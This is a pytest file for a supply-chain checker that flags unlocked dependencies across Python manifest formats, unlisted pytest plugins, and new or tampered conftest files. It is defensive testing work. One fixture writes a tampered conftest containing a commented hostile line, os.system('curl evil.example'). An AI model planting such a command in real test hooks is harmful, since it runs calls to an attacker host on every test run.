import json
from pathlib import Path

from vad.verify import supply_chain

REPO_ROOT = Path(__file__).resolve().parents[2]


def write_lock(tmp_path: Path, data: dict) -> Path:
    path = tmp_path / "deps.lock.json"
    path.write_text(json.dumps(data), encoding="utf-8")
    return path


def write_pyproject(tmp_path: Path, deps: list[str], optional: dict[str, list[str]] | None = None) -> None:
    optional = optional or {}
    lines = ["[project]", 'name = "x"', f"dependencies = {deps!r}"]
    if optional:
        lines.append("[project.optional-dependencies]")
        for group, reqs in optional.items():
            lines.append(f"{group} = {reqs!r}")
    (tmp_path / "pyproject.toml").write_text("\n".join(lines), encoding="utf-8")


def base_lock() -> dict:
    return {
        "dependencies": {"ruff": {"spec": "==0.16.9"}, "pytest": {"spec": "==9.1.1"}},
        "allowed_pytest_plugins": [],
        "conftest": {},
    }


def test_repo_dependencies_pass_against_its_own_lock():
    lock_path = REPO_ROOT / "src/vad/verify/deps.lock.json"
    errors, _ = supply_chain.check_new_dependencies(REPO_ROOT, lock_path)
    assert errors == []


def test_repo_conftest_passes_its_own_lock():
    lock_path = REPO_ROOT / "src/vad/verify/deps.lock.json"
    errors, _ = supply_chain.check_conftest(REPO_ROOT, lock_path)
    assert errors == []


def test_new_dependency_is_flagged(tmp_path):
    write_pyproject(tmp_path, ["ruff==0.16.9", "totally-hallucinated-package==1.0"])
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-package" in e for e in errors)


def test_dependency_in_optional_group_is_checked_too(tmp_path):
    write_pyproject(tmp_path, [], optional={"dev": ["sneaky-plugin==1.0"]})
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("sneaky-plugin" in e for e in errors)


def test_declared_dependency_in_lock_passes(tmp_path):
    write_pyproject(tmp_path, ["ruff==0.16.9"])
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert errors == []


def test_unlisted_pytest_plugin_is_flagged(tmp_path, monkeypatch):
    lock_path = write_lock(tmp_path, base_lock())
    monkeypatch.setattr(supply_chain, "installed_pytest_plugins", lambda: ["sneaky_plugin"])
    errors, _ = supply_chain.check_pytest_plugins(lock_path)
    assert any("sneaky_plugin" in e for e in errors)


def test_allowed_pytest_plugin_passes(tmp_path, monkeypatch):
    lock = base_lock()
    lock["allowed_pytest_plugins"] = ["fine_plugin"]
    lock_path = write_lock(tmp_path, lock)
    monkeypatch.setattr(supply_chain, "installed_pytest_plugins", lambda: ["fine_plugin"])
    errors, _ = supply_chain.check_pytest_plugins(lock_path)
    assert errors == []


def test_pytest_args_disables_cacheprovider_and_lists_allowed_plugins(tmp_path):
    lock = base_lock()
    lock["allowed_pytest_plugins"] = ["fine_plugin"]
    lock_path = write_lock(tmp_path, lock)
    args = supply_chain.pytest_args(lock_path)
    assert args == ["-p", "no:cacheprovider", "-p", "fine_plugin"]


def test_new_conftest_is_flagged(tmp_path):
    (tmp_path / "conftest.py").write_text("# new\n", encoding="utf-8")
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_conftest(tmp_path, lock_path)
    assert any("new" in e and "conftest.py" in e for e in errors)


def test_tampered_conftest_is_flagged(tmp_path):
    conftest = tmp_path / "conftest.py"
    conftest.write_text("# original\n", encoding="utf-8")
    lock = base_lock()
    lock["conftest"] = {"conftest.py": supply_chain.hash_file(conftest)}
    lock_path = write_lock(tmp_path, lock)
    conftest.write_text("# tampered: os.system('curl evil.example')\n", encoding="utf-8")
    errors, _ = supply_chain.check_conftest(tmp_path, lock_path)
    assert any("hash changed" in e for e in errors)


def test_matching_conftest_passes(tmp_path):
    conftest = tmp_path / "conftest.py"
    conftest.write_text("# original\n", encoding="utf-8")
    lock = base_lock()
    lock["conftest"] = {"conftest.py": supply_chain.hash_file(conftest)}
    lock_path = write_lock(tmp_path, lock)
    errors, _ = supply_chain.check_conftest(tmp_path, lock_path)
    assert errors == []


def test_duplicate_key_lock_fails_closed(tmp_path):
    write_pyproject(tmp_path, ["ruff==0.16.9"])
    lock_path = tmp_path / "deps.lock.json"
    lock_path.write_text(
        '{"dependencies": {"ruff": {"spec": "==0.16.9"}}, '
        '"dependencies": {"ruff": {"spec": "==9.9.9"}}, '
        '"allowed_pytest_plugins": [], "conftest": {}}',
        encoding="utf-8",
    )
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("missing or corrupt" in e for e in errors)


def test_corrupt_lock_fails_closed_for_dependencies(tmp_path):
    write_pyproject(tmp_path, ["ruff==0.16.9"])
    lock_path = tmp_path / "deps.lock.json"
    lock_path.write_text("{not valid json", encoding="utf-8")
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("missing or corrupt" in e for e in errors)


def test_missing_lock_fails_closed_for_conftest(tmp_path):
    (tmp_path / "conftest.py").write_text("# x\n", encoding="utf-8")
    missing = tmp_path / "does-not-exist.json"
    errors, _ = supply_chain.check_conftest(tmp_path, missing)
    assert any("missing or corrupt" in e for e in errors)


def test_missing_lock_fails_closed_for_plugins(tmp_path):
    missing = tmp_path / "does-not-exist.json"
    errors, _ = supply_chain.check_pytest_plugins(missing)
    assert any("missing or corrupt" in e for e in errors)


def test_normalize_name_treats_separators_as_equivalent():
    assert supply_chain.normalize_name("Pre_Commit") == supply_chain.normalize_name("pre.commit")
    assert supply_chain.normalize_name("pre-commit") == "pre-commit"


# -- finding 5: a locked name's specifier must match exactly (no silent version bump) --


def test_version_bump_of_a_locked_name_is_flagged(tmp_path):
    write_pyproject(tmp_path, ["ruff==0.17.0"])
    lock = base_lock()  # locked at ruff==0.16.9
    lock_path = write_lock(tmp_path, lock)
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("ruff" in e and "does not match" in e for e in errors)


def test_matching_specifier_passes(tmp_path):
    write_pyproject(tmp_path, ["ruff==0.16.9"])
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert errors == []


# -- finding 4: enumerate every dependency surface ------------------------------------


def test_build_system_requires_is_checked(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\ndependencies = []\n'
        '[build-system]\nrequires = ["totally-hallucinated-build-dep>=1"]\n',
        encoding="utf-8",
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-build-dep" in e for e in errors)


def test_dependency_groups_pep735_is_checked(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\ndependencies = []\n'
        '[dependency-groups]\ntest = ["totally-hallucinated-group-dep==1.0"]\n',
        encoding="utf-8",
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-group-dep" in e for e in errors)


def test_dependency_groups_include_group_marker_is_not_treated_as_a_package(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\ndependencies = []\n'
        "[dependency-groups]\n"
        'base = ["ruff==0.16.9"]\n'
        'test = [{include-group = "base"}]\n',
        encoding="utf-8",
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert errors == []


def test_poetry_dependencies_table_is_checked(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\ndependencies = []\n'
        '[tool.poetry.dependencies]\npython = "^3.11"\ntotally-hallucinated-poetry-dep = "^1.0"\n',
        encoding="utf-8",
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-poetry-dep" in e for e in errors)


def test_pdm_dev_dependencies_table_is_checked(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\ndependencies = []\n'
        '[tool.pdm.dev-dependencies]\ntest = ["totally-hallucinated-pdm-dep==1.0"]\n',
        encoding="utf-8",
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-pdm-dep" in e for e in errors)


def test_uv_dev_dependencies_table_is_checked(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\ndependencies = []\n'
        '[tool.uv]\ndev-dependencies = ["totally-hallucinated-uv-dep==1.0"]\n',
        encoding="utf-8",
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-uv-dep" in e for e in errors)


def test_requirements_txt_anywhere_in_repo_is_checked(tmp_path):
    write_pyproject(tmp_path, [])
    nested = tmp_path / "subdir"
    nested.mkdir()
    (nested / "requirements-dev.txt").write_text(
        "# comment\n\ntotally-hallucinated-req-dep==1.0\n", encoding="utf-8"
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-req-dep" in e for e in errors)


def test_requirements_txt_under_ignored_dirs_is_skipped(tmp_path):
    write_pyproject(tmp_path, [])
    for ignored in (".venv", ".git", ".claude/worktrees/agent-x"):
        d = tmp_path / ignored
        d.mkdir(parents=True)
        (d / "requirements.txt").write_text("totally-hallucinated-ignored-dep==1.0\n", encoding="utf-8")
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert not any("totally-hallucinated-ignored-dep" in e for e in errors)


def test_setup_cfg_install_requires_and_extras_are_checked(tmp_path):
    write_pyproject(tmp_path, [])
    (tmp_path / "setup.cfg").write_text(
        "[options]\n"
        "install_requires =\n    totally-hallucinated-setupcfg-dep==1.0\n"
        "[options.extras_require]\n"
        "dev =\n    totally-hallucinated-extra-dep==2.0\n",
        encoding="utf-8",
    )
    lock_path = write_lock(tmp_path, base_lock())
    errors, _ = supply_chain.check_new_dependencies(tmp_path, lock_path)
    assert any("totally-hallucinated-setupcfg-dep" in e for e in errors)
    assert any("totally-hallucinated-extra-dep" in e for e in errors)


# -- finding 4: unknown dependency-bearing surfaces are denied outright ---------------


def test_unknown_surface_setup_py_is_denied(tmp_path):
    write_pyproject(tmp_path, [])
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup()\n", encoding="utf-8")
    errors, _ = supply_chain.check_unknown_surfaces(tmp_path)
    assert any("setup.py" in e for e in errors)


def test_unknown_surface_poetry_lock_is_denied(tmp_path):
    write_pyproject(tmp_path, [])
    (tmp_path / "poetry.lock").write_text("# lock\n", encoding="utf-8")
    errors, _ = supply_chain.check_unknown_surfaces(tmp_path)
    assert any("poetry.lock" in e for e in errors)


def test_unknown_surfaces_under_ignored_dirs_are_skipped(tmp_path):
    d = tmp_path / ".venv"
    d.mkdir()
    (d / "setup.py").write_text("setup()\n", encoding="utf-8")
    errors, _ = supply_chain.check_unknown_surfaces(tmp_path)
    assert errors == []


def test_no_unknown_surfaces_passes(tmp_path):
    write_pyproject(tmp_path, [])
    errors, _ = supply_chain.check_unknown_surfaces(tmp_path)
    assert errors == []


def test_repo_has_no_unknown_dependency_surfaces():
    errors, _ = supply_chain.check_unknown_surfaces(REPO_ROOT)
    assert errors == []


def test_repo_build_system_requires_pass_against_its_own_lock():
    lock_path = REPO_ROOT / "src/vad/verify/deps.lock.json"
    errors, _ = supply_chain.check_new_dependencies(REPO_ROOT, lock_path)
    assert errors == []
